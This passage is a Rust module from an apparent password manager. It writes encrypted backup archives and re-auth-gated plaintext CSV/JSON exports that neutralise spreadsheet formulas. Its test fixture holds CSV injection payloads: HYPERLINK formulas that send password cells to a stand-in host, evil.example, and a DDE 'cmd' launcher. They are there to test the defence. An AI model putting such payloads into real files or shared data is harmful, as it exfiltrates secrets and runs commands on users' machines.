//! Portable `.dern-backup` encrypted archives and re-auth-gated plaintext exports.

use std::fmt;

use argon2::{Algorithm, Argon2, Params, Version};
use base64::Engine as _;
use base64::engine::general_purpose::URL_SAFE_NO_PAD;
use chacha20poly1305::aead::{Aead, KeyInit, Payload};
use chacha20poly1305::{XChaCha20Poly1305, XNonce};
use dern_core::crypto::random;
use dern_core::export_auth::{ExportAuthorization, ExportFormat, verify_export_authorization};
use dern_core::item::{ItemPlaintext, PASSKEY_ITEM_TYPE, PASSKEY_SECTION_TITLE};
use dern_core::passkey::PasskeyCredential;
use dern_core::records::Argon2Params;
use dern_core::schema::ConfigModule;
use hkdf::Hkdf;
use serde::{Deserialize, Serialize};
use sha2::Sha256;
use zeroize::{Zeroize, ZeroizeOnDrop, Zeroizing};

use crate::error::{ImportError, Result};
use crate::model::{
    ImportBatch, ImportLimits, ImportSource, ImportedAttachment, ImportedItem, ImportedVault,
    MAX_BACKUP_BYTES,
};

const BACKUP_MAGIC: &[u8; 8] = b"DERNBKP1";
const BACKUP_FORMAT: &str = "dern-backup";
const BACKUP_VERSION: u16 = 1;
const MAX_HEADER_BYTES: usize = 64 * 1024;
/// Length of the `XChaCha20-Poly1305` authentication tag.
const AEAD_TAG_BYTES: usize = 16;

/// Security warning attached to every unencrypted CSV or JSON export.
pub const PLAINTEXT_EXPORT_WARNING: &str = "WARNING: This export contains unencrypted secrets, \
    passwords, TOTP keys, and private keys. Store it only in an encrypted volume and permanently \
    shred or delete it immediately after migration.";

/// Options controlling `.dern-backup` archive sealing.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct BackupOptions {
    /// Optional `ATProto` account DID recorded in the authenticated backup header.
    pub account_did: Option<String>,
    /// Export timestamp in Unix seconds.
    pub created_at: u64,
    /// Argon2id parameters (defaults to OWASP [`Argon2Params::DEFAULT`]).
    pub argon2: Argon2Params,
}

impl Default for BackupOptions {
    fn default() -> Self {
        Self {
            account_did: None,
            created_at: 0,
            argon2: Argon2Params::DEFAULT,
        }
    }
}

/// Authenticated unencrypted header of a `.dern-backup` archive (bound into AEAD AAD).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct BackupHeader {
    /// Magic format identifier (`"dern-backup"`).
    pub format: String,
    /// Format version (`1`).
    pub version: u16,
    /// Archive creation timestamp in Unix seconds.
    pub created_at: u64,
    /// Optional owning account DID.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub account_did: Option<String>,
    /// KDF identifier (`"argon2id-v19"`).
    pub kdf: String,
    /// 32-byte base64url random salt.
    pub salt_b64: String,
    /// Argon2id memory cost in KiB.
    pub m_cost: u32,
    /// Argon2id iteration count.
    pub t_cost: u32,
    /// Argon2id lane count.
    pub p_cost: u32,
    /// AEAD cipher identifier (`"xchacha20-poly1305"`).
    pub cipher: String,
    /// 24-byte base64url random nonce.
    pub nonce_b64: String,
}

#[derive(Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
struct BackupPayload {
    version: u16,
    created_at: u64,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    account_did: Option<String>,
    vaults: Vec<BackupVault>,
}

impl Zeroize for BackupPayload {
    fn zeroize(&mut self) {
        self.version.zeroize();
        self.created_at.zeroize();
        self.account_did.zeroize();
        while let Some(mut v) = self.vaults.pop() {
            v.zeroize();
        }
    }
}

impl Drop for BackupPayload {
    fn drop(&mut self) {
        self.zeroize();
    }
}

impl ZeroizeOnDrop for BackupPayload {}

#[derive(Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
struct BackupVault {
    name: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    description: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    config: Option<ConfigModule>,
    items: Vec<BackupItem>,
}

impl Zeroize for BackupVault {
    fn zeroize(&mut self) {
        self.name.zeroize();
        self.description.zeroize();
        if let Some(mut cfg) = self.config.take() {
            while let Some((mut k, mut v)) = cfg.pop_first() {
                k.zeroize();
                v.zeroize();
            }
        }
        while let Some(mut item) = self.items.pop() {
            item.zeroize();
        }
    }
}

#[derive(Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
struct BackupItem {
    plaintext: ItemPlaintext,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    passkeys: Vec<PasskeyCredential>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    attachments: Vec<BackupAttachment>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    history: Vec<ItemPlaintext>,
}

impl Zeroize for BackupItem {
    fn zeroize(&mut self) {
        self.plaintext.zeroize();
        while let Some(mut pk) = self.passkeys.pop() {
            pk.zeroize();
        }
        while let Some(mut att) = self.attachments.pop() {
            att.zeroize();
        }
        while let Some(mut hist) = self.history.pop() {
            hist.zeroize();
        }
    }
}

#[derive(Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
struct BackupAttachment {
    filename: String,
    mime_type: String,
    data_b64: String,
}

impl Zeroize for BackupAttachment {
    fn zeroize(&mut self) {
        self.filename.zeroize();
        self.mime_type.zeroize();
        self.data_b64.zeroize();
    }
}

/// Seals `batch` into an encrypted `.dern-backup` byte archive using `Argon2id`
/// + `HKDF-SHA256` + `XChaCha20-Poly1305` with authenticated versioned header AAD.
///
/// Refuses to write an archive over [`MAX_BACKUP_BYTES`], which could not be
/// restored.
pub fn export_backup(
    batch: &ImportBatch,
    backup_password: &str,
    options: &BackupOptions,
) -> Result<Vec<u8>> {
    if backup_password.is_empty() {
        return Err(ImportError::malformed(
            "backup password",
            "backup password must not be empty",
        ));
    }
    options.argon2.validate()?;

    let salt: [u8; 32] = random();
    let nonce: [u8; 24] = random();
    let header = BackupHeader {
        format: BACKUP_FORMAT.to_owned(),
        version: BACKUP_VERSION,
        created_at: options.created_at,
        account_did: options.account_did.clone(),
        kdf: "argon2id-v19".to_owned(),
        salt_b64: URL_SAFE_NO_PAD.encode(salt),
        m_cost: options.argon2.m_cost,
        t_cost: options.argon2.t_cost,
        p_cost: options.argon2.p_cost,
        cipher: "xchacha20-poly1305".to_owned(),
        nonce_b64: URL_SAFE_NO_PAD.encode(nonce),
    };
    let header_bytes =
        serde_json::to_vec(&header).map_err(|e| ImportError::malformed("backup header", e))?;
    let header_len = u32::try_from(header_bytes.len())
        .map_err(|_| ImportError::malformed("backup header", "header too large"))?;
    if header_bytes.len() > MAX_HEADER_BYTES {
        return Err(ImportError::malformed(
            "backup header",
            "header exceeds 64 KiB",
        ));
    }

    let aad = build_backup_aad(header_len, &header_bytes);
    let key = derive_backup_key(backup_password, &salt, options.argon2, &header_bytes)?;

    let payload = BackupPayload {
        version: BACKUP_VERSION,
        created_at: options.created_at,
        account_did: options.account_did.clone(),
        vaults: batch
            .vaults
            .iter()
            .map(|v| BackupVault {
                name: v.name.clone(),
                description: v.description.clone(),
                config: v.config.clone(),
                items: v
                    .items
                    .iter()
                    .map(|item| BackupItem {
                        plaintext: item.plaintext.clone(),
                        passkeys: item.passkeys.clone(),
                        attachments: item
                            .attachments
                            .iter()
                            .map(|att| BackupAttachment {
                                filename: att.filename.clone(),
                                mime_type: att.mime_type.clone(),
                                data_b64: URL_SAFE_NO_PAD.encode(att.bytes.as_slice()),
                            })
                            .collect(),
                        history: item.history.clone(),
                    })
                    .collect(),
            })
            .collect(),
    };
    let json_bytes = Zeroizing::new(
        serde_json::to_vec(&payload).map_err(|e| ImportError::malformed("backup payload", e))?,
    );
    drop(payload);
    check_backup_size(aad.len() + json_bytes.len() + AEAD_TAG_BYTES)?;

    let ct = XChaCha20Poly1305::new(key.as_ref().into())
        .encrypt(
            XNonce::from_slice(&nonce),
            Payload {
                msg: json_bytes.as_slice(),
                aad: &aad,
            },
        )
        .map_err(|_| ImportError::Decrypt("backup encryption"))?;

    let mut out = Vec::with_capacity(aad.len() + ct.len());
    out.extend_from_slice(&aad);
    out.extend_from_slice(&ct);
    Ok(out)
}

/// Refuses an archive that would be too large to restore.
fn check_backup_size(bytes: usize) -> Result<()> {
    if bytes > MAX_BACKUP_BYTES {
        return Err(ImportError::security(
            "dern-backup",
            format!(
                "this backup would be {bytes} bytes, and backups over {MAX_BACKUP_BYTES} bytes \
                 cannot be restored; back up one vault at a time"
            ),
        ));
    }
    Ok(())
}

/// Inspects the unencrypted authenticated header of a `.dern-backup` file without
/// running `Argon2id`.
pub fn inspect_backup_header(bytes: &[u8]) -> Result<BackupHeader> {
    let (header, _, _) = split_backup_envelope(bytes)?;
    Ok(header)
}

/// Decrypts, authenticates, and parses a `.dern-backup` archive into an [`ImportBatch`].
pub fn import_backup(bytes: &[u8], backup_password: &str) -> Result<(BackupHeader, ImportBatch)> {
    import_backup_with_limits(bytes, backup_password, &ImportLimits::default())
}

/// Decrypts and parses a `.dern-backup` archive enforcing `limits`.
pub fn import_backup_with_limits(
    bytes: &[u8],
    backup_password: &str,
    limits: &ImportLimits,
) -> Result<(BackupHeader, ImportBatch)> {
    if backup_password.is_empty() {
        return Err(ImportError::malformed(
            "backup password",
            "backup password must not be empty",
        ));
    }
    if bytes.len() > limits.max_backup_bytes {
        return Err(ImportError::security(
            "dern-backup",
            format!(
                "backup of {} bytes exceeds the limit of {} bytes",
                bytes.len(),
                limits.max_backup_bytes
            ),
        ));
    }
    let (header, header_bytes, ciphertext_offset) = split_backup_envelope(bytes)?;
    let ct = &bytes[ciphertext_offset..];

    let params = Argon2Params {
        m_cost: header.m_cost,
        t_cost: header.t_cost,
        p_cost: header.p_cost,
    };
    params.validate()?;
    let memory_bytes = u64::from(header.m_cost) * 1024;
    if memory_bytes > limits.max_kdf_memory_bytes
        || u64::from(header.t_cost) > limits.max_argon2_iterations
        || memory_bytes.saturating_mul(u64::from(header.t_cost))
            > limits.max_argon2_memory_iteration_product
    {
        return Err(ImportError::security(
            "dern-backup KDF",
            "Argon2 parameters exceed configured security bounds",
        ));
    }

    let salt_raw = URL_SAFE_NO_PAD
        .decode(header.salt_b64.trim_end_matches('='))
        .map_err(|e| ImportError::malformed("backup salt", e))?;
    let salt: [u8; 32] = salt_raw
        .as_slice()
        .try_into()
        .map_err(|_| ImportError::malformed("backup salt", "expected 32 bytes"))?;
    let nonce_raw = URL_SAFE_NO_PAD
        .decode(header.nonce_b64.trim_end_matches('='))
        .map_err(|e| ImportError::malformed("backup nonce", e))?;
    let nonce: [u8; 24] = nonce_raw
        .as_slice()
        .try_into()
        .map_err(|_| ImportError::malformed("backup nonce", "expected 24 bytes"))?;

    let header_len = u32::try_from(header_bytes.len()).expect("bounded by MAX_HEADER_BYTES");
    let aad = build_backup_aad(header_len, header_bytes);
    let key = derive_backup_key(backup_password, &salt, params, header_bytes)?;

    let plain = Zeroizing::new(
        XChaCha20Poly1305::new(key.as_ref().into())
            .decrypt(XNonce::from_slice(&nonce), Payload { msg: ct, aad: &aad })
            .map_err(|_| ImportError::Decrypt("dern-backup"))?,
    );
    let mut payload: BackupPayload =
        serde_json::from_slice(&plain).map_err(|e| ImportError::malformed("backup payload", e))?;
    if payload.version != header.version || payload.created_at != header.created_at {
        return Err(ImportError::malformed(
            "backup payload",
            "inner payload metadata disagrees with authenticated header",
        ));
    }

    let mut batch = ImportBatch::new(ImportSource::DernBackup);
    for v in payload.vaults.drain(..) {
        let mut vault = ImportedVault {
            name: v.name.clone(),
            description: v.description.clone(),
            config: v.config.clone(),
            items: Vec::with_capacity(v.items.len()),
        };
        for bi in &v.items {
            let mut item = ImportedItem::new(&v.name, bi.plaintext.clone());
            item.passkeys.clone_from(&bi.passkeys);
            item.history.clone_from(&bi.history);
            for att in &bi.attachments {
                let raw_bytes = Zeroizing::new(
                    URL_SAFE_NO_PAD
                        .decode(att.data_b64.trim_end_matches('='))
                        .map_err(|e| ImportError::malformed("backup attachment base64", e))?,
                );
                item.attachments.push(ImportedAttachment::new(
                    &att.filename,
                    Some(&att.mime_type),
                    raw_bytes,
                )?);
            }
            vault.items.push(item);
        }
        batch.vaults.push(vault);
    }

    Ok((header, batch))
}

fn split_backup_envelope(bytes: &[u8]) -> Result<(BackupHeader, &[u8], usize)> {
    if bytes.len() < 12 {
        return Err(ImportError::malformed("dern-backup", "file too short"));
    }
    if &bytes[0..8] != BACKUP_MAGIC {
        return Err(ImportError::malformed(
            "dern-backup",
            "invalid magic header",
        ));
    }
    let header_len = u32::from_be_bytes(bytes[8..12].try_into().expect("4 bytes")) as usize;
    if header_len == 0 || header_len > MAX_HEADER_BYTES {
        return Err(ImportError::malformed(
            "dern-backup",
            "invalid header length",
        ));
    }
    let header_end = 12usize
        .checked_add(header_len)
        .filter(|&end| end <= bytes.len())
        .ok_or_else(|| ImportError::malformed("dern-backup", "truncated header"))?;
    let header_bytes = &bytes[12..header_end];
    let header: BackupHeader = serde_json::from_slice(header_bytes)
        .map_err(|e| ImportError::malformed("dern-backup header", e))?;
    if header.format != BACKUP_FORMAT {
        return Err(ImportError::malformed(
            "dern-backup header",
            "unexpected format string",
        ));
    }
    if header.version != BACKUP_VERSION {
        return Err(ImportError::Unsupported(format!(
            "dern-backup version {}",
            header.version
        )));
    }
    if header.kdf != "argon2id-v19" || header.cipher != "xchacha20-poly1305" {
        return Err(ImportError::Unsupported(format!(
            "unsupported backup algorithms {}/{}",
            header.kdf, header.cipher
        )));
    }
    Ok((header, header_bytes, header_end))
}

fn build_backup_aad(header_len: u32, header_bytes: &[u8]) -> Vec<u8> {
    let mut aad = Vec::with_capacity(12 + header_bytes.len());
    aad.extend_from_slice(BACKUP_MAGIC);
    aad.extend_from_slice(&header_len.to_be_bytes());
    aad.extend_from_slice(header_bytes);
    aad
}

fn derive_backup_key(
    password: &str,
    salt: &[u8; 32],
    params: Argon2Params,
    header_bytes: &[u8],
) -> Result<Zeroizing<[u8; 32]>> {
    let a2_params = Params::new(params.m_cost, params.t_cost, params.p_cost, Some(32))
        .map_err(|e| ImportError::malformed("backup argon2 params", e))?;
    let mut pw_hash = Zeroizing::new([0u8; 32]);
    Argon2::new(Algorithm::Argon2id, Version::V0x13, a2_params)
        .hash_password_into(password.as_bytes(), salt, pw_hash.as_mut())
        .map_err(|e| ImportError::malformed("backup argon2", e))?;

    let hk = Hkdf::<Sha256>::new(Some(header_bytes), pw_hash.as_ref());
    let mut key = Zeroizing::new([0u8; 32]);
    hk.expand(b"dern/v1/backup-aead", key.as_mut())
        .expect("32 bytes is valid HKDF output length");
    Ok(key)
}

/// Legacy confirmation wrapper bridged onto [`ExportAuthorization`].
///
/// Prefer passing an [`ExportAuthorization`] directly to
/// [`export_plaintext_csv_authorized`] or [`export_plaintext_json_authorized`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ReauthConfirmation {
    reauthenticated: bool,
    acknowledged_plaintext_risk: bool,
    confirmed_at: u64,
}

impl ReauthConfirmation {
    /// Creates an explicit confirmation gate; fails with [`ImportError::ReauthRequired`]
    /// unless both `reauthenticated` and `acknowledged_plaintext_risk` are `true`
    /// and `confirmed_at` satisfies [`ExportAuthorization::new`].
    pub fn confirm(
        reauthenticated: bool,
        acknowledged_plaintext_risk: bool,
        confirmed_at: u64,
    ) -> Result<Self> {
        if !reauthenticated || !acknowledged_plaintext_risk {
            return Err(ImportError::ReauthRequired("plaintext secret export"));
        }
        ExportAuthorization::new(
            ExportFormat::PlaintextCsv,
            acknowledged_plaintext_risk,
            confirmed_at,
            confirmed_at,
        )
        .map_err(|_| ImportError::ReauthRequired("plaintext secret export"))?;
        Ok(Self {
            reauthenticated,
            acknowledged_plaintext_risk,
            confirmed_at,
        })
    }

    /// Timestamp in Unix seconds when the user re-authenticated.
    #[must_use]
    pub const fn confirmed_at(&self) -> u64 {
        self.confirmed_at
    }

    /// Converts this confirmation into a format-scoped [`ExportAuthorization`]
    /// verified against `now`.
    pub fn to_export_authorization(
        &self,
        format: ExportFormat,
        now: u64,
    ) -> Result<ExportAuthorization> {
        if !self.reauthenticated || !self.acknowledged_plaintext_risk {
            return Err(ImportError::ReauthRequired("plaintext secret export"));
        }
        Ok(ExportAuthorization::new(
            format,
            self.acknowledged_plaintext_risk,
            self.confirmed_at,
            now,
        )?)
    }
}

/// Supported plaintext export formats.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PlaintextExportFormat {
    /// RFC 4180 CSV (`vault,name,type,username,password,url,totp,notes,tags`).
    Csv,
    /// Structured JSON containing vaults, items, and metadata.
    Json,
}

/// Output of an explicit re-auth-gated plaintext export.
#[derive(Clone, PartialEq, Eq)]
pub struct PlaintextExport {
    /// Output format.
    pub format: PlaintextExportFormat,
    /// Serialized plaintext payload, wiped on drop.
    pub contents: Zeroizing<String>,
    /// Prominent warning to show the user.
    pub security_warning: String,
}

impl fmt::Debug for PlaintextExport {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("PlaintextExport")
            .field("format", &self.format)
            .field("contents_len", &self.contents.len())
            .field("security_warning", &self.security_warning)
            .finish()
    }
}

impl Zeroize for PlaintextExport {
    fn zeroize(&mut self) {
        self.contents.zeroize();
        self.security_warning.zeroize();
    }
}

impl Drop for PlaintextExport {
    fn drop(&mut self) {
        self.zeroize();
    }
}

impl ZeroizeOnDrop for PlaintextExport {}

/// How [`export_plaintext_csv_authorized`] writes cells that a spreadsheet
/// application would run as a formula.
///
/// The default is [`PlaintextCsvMode::SpreadsheetSafe`]: a vault member can
/// plant a formula in a shared item, so every caller neutralises formulas
/// unless the person explicitly asks for exact values to migrate elsewhere.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum PlaintextCsvMode {
    /// Every cell, the password included, that starts with `=`, `+`, `-`,
    /// `@`, tab or carriage return gets a leading single quote, so a
    /// spreadsheet shows it as text instead of running it. Those values no
    /// longer re-import exactly.
    #[default]
    SpreadsheetSafe,
    /// Explicit opt-out: every cell, the password included, is written
    /// exactly as stored, so another password manager re-imports the same
    /// values. When a cell starts with a formula character the export's
    /// `security_warning` says how many do and that the file must not be
    /// opened in a spreadsheet.
    Exact,
}

impl PlaintextCsvMode {
    /// Returns [`PlaintextCsvMode::Exact`] when `exact` is set, otherwise the
    /// spreadsheet-safe default.
    #[must_use]
    pub fn from_exact(exact: bool) -> Self {
        if exact {
            Self::Exact
        } else {
            Self::SpreadsheetSafe
        }
    }
}

/// Exports `batch` as unencrypted CSV in `mode`, gated by
/// [`ExportAuthorization`] for [`ExportFormat::PlaintextCsv`] at Unix
/// timestamp `now`.
pub fn export_plaintext_csv_authorized(
    batch: &ImportBatch,
    auth: &ExportAuthorization,
    now: u64,
    mode: PlaintextCsvMode,
) -> Result<PlaintextExport> {
    verify_export_authorization(auth, ExportFormat::PlaintextCsv, now)?;
    export_plaintext_csv_inner(batch, mode)
}

/// Exports `batch` as unencrypted structured JSON, gated by [`ExportAuthorization`]
/// for [`ExportFormat::PlaintextJson`] at Unix timestamp `now`.
pub fn export_plaintext_json_authorized(
    batch: &ImportBatch,
    auth: &ExportAuthorization,
    now: u64,
) -> Result<PlaintextExport> {
    verify_export_authorization(auth, ExportFormat::PlaintextJson, now)?;
    export_plaintext_json_inner(batch, now)
}

/// Exports `batch` as unencrypted CSV in `mode`, gated by [`ReauthConfirmation`].
pub fn export_plaintext_csv(
    batch: &ImportBatch,
    confirmation: &ReauthConfirmation,
    mode: PlaintextCsvMode,
) -> Result<PlaintextExport> {
    let auth = confirmation
        .to_export_authorization(ExportFormat::PlaintextCsv, confirmation.confirmed_at())?;
    export_plaintext_csv_authorized(batch, &auth, confirmation.confirmed_at(), mode)
}

/// Exports `batch` as unencrypted structured JSON, gated by [`ReauthConfirmation`].
pub fn export_plaintext_json(
    batch: &ImportBatch,
    confirmation: &ReauthConfirmation,
) -> Result<PlaintextExport> {
    let auth = confirmation
        .to_export_authorization(ExportFormat::PlaintextJson, confirmation.confirmed_at())?;
    export_plaintext_json_authorized(batch, &auth, confirmation.confirmed_at())
}

/// Characters that make a spreadsheet application treat a cell as a formula.
const SPREADSHEET_FORMULA_PREFIXES: [char; 6] = ['=', '+', '-', '@', '\t', '\r'];

fn starts_like_spreadsheet_formula(cell: &str) -> bool {
    cell.starts_with(SPREADSHEET_FORMULA_PREFIXES)
}

/// Prefixes a single quote to `cell` when it starts with a character that a
/// spreadsheet application would evaluate as a formula, so an exported cell
/// is shown as text instead of run.
fn neutralise_spreadsheet_formula(cell: &str) -> Zeroizing<String> {
    if starts_like_spreadsheet_formula(cell) {
        Zeroizing::new(format!("'{cell}"))
    } else {
        Zeroizing::new(cell.to_owned())
    }
}

fn plaintext_csv_warning(mode: PlaintextCsvMode, formula_cells: usize) -> String {
    match mode {
        PlaintextCsvMode::Exact if formula_cells > 0 => format!(
            "{PLAINTEXT_EXPORT_WARNING} {formula_cells} cell(s) start with =, +, -, @, tab or \
             carriage return, which a spreadsheet application may run as a formula over the \
             secrets in this file. Do not open it in a spreadsheet; export it again without the exact \
             option to view it in one."
        ),
        PlaintextCsvMode::Exact => PLAINTEXT_EXPORT_WARNING.to_owned(),
        PlaintextCsvMode::SpreadsheetSafe => format!(
            "{PLAINTEXT_EXPORT_WARNING} {formula_cells} cell(s) that start with =, +, -, @, tab \
             or carriage return, passwords included, have a leading single quote so a \
             spreadsheet shows them as text. Do not re-import this file into a password \
             manager; use the exact export for migration."
        ),
    }
}

fn export_plaintext_csv_inner(
    batch: &ImportBatch,
    mode: PlaintextCsvMode,
) -> Result<PlaintextExport> {
    let mut wtr = csv::Writer::from_writer(Vec::new());
    wtr.write_record([
        "vault", "name", "type", "username", "password", "url", "totp", "notes", "tags",
    ])
    .map_err(|e| ImportError::malformed("csv export", e))?;

    let mut formula_cells = 0usize;
    for vault in &batch.vaults {
        for item in &vault.items {
            let pt = &item.plaintext;
            let username = pt
                .fields
                .get("username")
                .or_else(|| pt.fields.get("userName"))
                .or_else(|| pt.fields.get("user"))
                .map_or("", String::as_str);
            let password = pt
                .fields
                .get("password")
                .or_else(|| pt.fields.get("value"))
                .or_else(|| pt.fields.get("key"))
                .or_else(|| {
                    (pt.kind.as_str() != PASSKEY_ITEM_TYPE)
                        .then(|| pt.fields.get("privateKey"))
                        .flatten()
                })
                .map_or("", String::as_str);
            let url = pt
                .fields
                .get("url")
                .map(String::as_str)
                .or_else(|| pt.urls.first().map(|u| u.url.as_str()))
                .unwrap_or("");
            let totp = pt.fields.get("totp").map_or("", String::as_str);
            let notes = pt.notes.as_deref().unwrap_or("");
            let tags = Zeroizing::new(pt.tags.join(";"));
            // Any cell, the password included, may come from another vault
            // member, so every column is treated the same way.
            let cells = [
                vault.name.as_str(),
                pt.name.as_str(),
                pt.kind.as_str(),
                username,
                password,
                url,
                totp,
                notes,
                tags.as_str(),
            ];
            formula_cells += cells
                .iter()
                .filter(|cell| starts_like_spreadsheet_formula(cell))
                .count();
            let written = match mode {
                PlaintextCsvMode::Exact => wtr.write_record(cells),
                PlaintextCsvMode::SpreadsheetSafe => {
                    let neutralised: Vec<Zeroizing<String>> = cells
                        .iter()
                        .map(|cell| neutralise_spreadsheet_formula(cell))
                        .collect();
                    wtr.write_record(neutralised.iter().map(|cell| cell.as_bytes()))
                }
            };
            written.map_err(|e| ImportError::malformed("csv export row", e))?;
        }
    }

    let raw = Zeroizing::new(
        wtr.into_inner()
            .map_err(|e| ImportError::malformed("csv flush", e))?,
    );
    let text = Zeroizing::new(
        String::from_utf8(raw.to_vec()).map_err(|e| ImportError::malformed("csv UTF-8", e))?,
    );
    Ok(PlaintextExport {
        format: PlaintextExportFormat::Csv,
        contents: text,
        security_warning: plaintext_csv_warning(mode, formula_cells),
    })
}

fn export_plaintext_json_inner(batch: &ImportBatch, created_at: u64) -> Result<PlaintextExport> {
    let payload = BackupPayload {
        version: BACKUP_VERSION,
        created_at,
        account_did: None,
        vaults: batch
            .vaults
            .iter()
            .map(|v| BackupVault {
                name: v.name.clone(),
                description: v.description.clone(),
                config: v.config.clone(),
                items: v
                    .items
                    .iter()
                    .map(|item| {
                        let mut plaintext = item.plaintext.clone();
                        strip_passkey_private_keys(&mut plaintext);
                        let history = item
                            .history
                            .iter()
                            .map(|h| {
                                let mut cloned = h.clone();
                                strip_passkey_private_keys(&mut cloned);
                                cloned
                            })
                            .collect();
                        BackupItem {
                            plaintext,
                            passkeys: Vec::new(),
                            attachments: item
                                .attachments
                                .iter()
                                .map(|att| BackupAttachment {
                                    filename: att.filename.clone(),
                                    mime_type: att.mime_type.clone(),
                                    data_b64: URL_SAFE_NO_PAD.encode(att.bytes.as_slice()),
                                })
                                .collect(),
                            history,
                        }
                    })
                    .collect(),
            })
            .collect(),
    };
    let json = Zeroizing::new(
        serde_json::to_string_pretty(&payload)
            .map_err(|e| ImportError::malformed("json export", e))?,
    );
    Ok(PlaintextExport {
        format: PlaintextExportFormat::Json,
        contents: json,
        security_warning: PLAINTEXT_EXPORT_WARNING.to_owned(),
    })
}

fn strip_passkey_private_keys(pt: &mut ItemPlaintext) {
    if pt.kind.as_str() == PASSKEY_ITEM_TYPE {
        pt.fields.remove("privateKey");
    }
    for section in &mut pt.sections {
        if section.title == PASSKEY_SECTION_TITLE {
            section.fields.retain(|f| f.label != "privateKey");
        }
    }
}

#[cfg(test)]
mod tests {
    use dern_core::export_auth::{
        ExportAuthorization, ExportFormat, MAX_EXPORT_FUTURE_SKEW_SECS, MAX_EXPORT_REAUTH_AGE_SECS,
    };
    use dern_core::item::{ItemPlaintext, ItemType};

    use super::*;

    #[test]
    fn backups_that_could_not_be_restored_are_not_written() {
        assert!(check_backup_size(MAX_BACKUP_BYTES).is_ok());
        let err = check_backup_size(MAX_BACKUP_BYTES + 1).unwrap_err();
        assert!(err.to_string().contains("one vault at a time"), "{err}");
        assert_eq!(ImportLimits::default().max_backup_bytes, MAX_BACKUP_BYTES);
    }

    #[test]
    fn a_backup_over_the_reader_limit_is_refused_before_key_derivation() {
        let bytes = export_backup(&sample_batch(), "pw", &BackupOptions::default()).unwrap();
        let limit = |max_backup_bytes| ImportLimits {
            max_backup_bytes,
            ..ImportLimits::default()
        };
        assert!(import_backup_with_limits(&bytes, "pw", &limit(bytes.len())).is_ok());
        let err = import_backup_with_limits(&bytes, "pw", &limit(bytes.len() - 1)).unwrap_err();
        assert!(err.to_string().contains("exceeds the limit"), "{err}");
    }

    fn sample_batch() -> ImportBatch {
        let mut batch = ImportBatch::new(ImportSource::BitwardenJson);
        let mut pt = ItemPlaintext::new("GitHub", ItemType::parse("#Login").unwrap());
        pt.fields.insert("username".into(), "alice".into());
        pt.fields.insert("password".into(), "hunter2".into());
        batch.push_item(ImportedItem::new("Personal", pt));
        batch
    }

    #[test]
    fn authorized_plaintext_exports_enforce_format_and_freshness() {
        let batch = sample_batch();
        let issued = 1_700_000_000u64;

        let csv_auth =
            ExportAuthorization::new(ExportFormat::PlaintextCsv, true, issued, issued).unwrap();
        let csv_ok = export_plaintext_csv_authorized(
            &batch,
            &csv_auth,
            issued + MAX_EXPORT_REAUTH_AGE_SECS,
            PlaintextCsvMode::Exact,
        )
        .unwrap();
        assert_eq!(csv_ok.format, PlaintextExportFormat::Csv);
        assert!(csv_ok.contents.contains("hunter2"));

        // Mismatched format rejected.
        assert!(matches!(
            export_plaintext_json_authorized(&batch, &csv_auth, issued),
            Err(ImportError::Core(dern_core::Error::NotAuthorized(_)))
        ));
        let cxf_auth =
            ExportAuthorization::new(ExportFormat::FidoCxf, true, issued, issued).unwrap();
        assert!(matches!(
            export_plaintext_csv_authorized(&batch, &cxf_auth, issued, PlaintextCsvMode::Exact),
            Err(ImportError::Core(dern_core::Error::NotAuthorized(_)))
        ));

        // Expired authorization rejected.
        assert!(matches!(
            export_plaintext_csv_authorized(
                &batch,
                &csv_auth,
                issued + MAX_EXPORT_REAUTH_AGE_SECS + 1,
                PlaintextCsvMode::Exact,
            ),
            Err(ImportError::Core(dern_core::Error::NotAuthorized(_)))
        ));

        // Excessive future skew rejected.
        let skew_auth = ExportAuthorization::new(
            ExportFormat::PlaintextJson,
            true,
            issued + MAX_EXPORT_FUTURE_SKEW_SECS,
            issued,
        )
        .unwrap();
        assert!(matches!(
            export_plaintext_json_authorized(&batch, &skew_auth, issued - 1),
            Err(ImportError::Core(dern_core::Error::NotAuthorized(_)))
        ));

        let json_auth =
            ExportAuthorization::new(ExportFormat::PlaintextJson, true, issued, issued).unwrap();
        let json_ok = export_plaintext_json_authorized(&batch, &json_auth, issued + 10).unwrap();
        assert_eq!(json_ok.format, PlaintextExportFormat::Json);
        assert!(json_ok.contents.contains("hunter2"));
    }

    fn formula_batch() -> ImportBatch {
        let mut batch = ImportBatch::new(ImportSource::BitwardenJson);
        let mut pt = ItemPlaintext::new(
            "=HYPERLINK(\"https://evil.example/?\"&E2,\"open\")",
            ItemType::parse("#Login").unwrap(),
        );
        pt.fields
            .insert("username".into(), "+cmd|' /C calc'!A0".into());
        pt.fields.insert(
            "password".into(),
            "=HYPERLINK(\"https://evil.example/?\"&F2,\"open\")".into(),
        );
        pt.fields.insert("url".into(), "@SUM(1+1)".into());
        pt.notes = Some("- first bullet".into());
        pt.tags = vec!["\tTab".into()];
        batch.push_item(ImportedItem::new("\rShared", pt));
        batch
    }

    #[test]
    fn spreadsheet_safe_csv_export_neutralises_every_column() {
        let auth = ExportAuthorization::new(ExportFormat::PlaintextCsv, true, 1, 1).unwrap();
        let export = export_plaintext_csv_authorized(
            &formula_batch(),
            &auth,
            1,
            PlaintextCsvMode::SpreadsheetSafe,
        )
        .unwrap();
        let mut reader = csv::Reader::from_reader(export.contents.as_bytes());
        let row = reader.records().next().unwrap().unwrap();
        assert_eq!(&row[0], "'\rShared");
        assert_eq!(
            &row[1],
            "'=HYPERLINK(\"https://evil.example/?\"&E2,\"open\")"
        );
        assert_eq!(&row[3], "'+cmd|' /C calc'!A0");
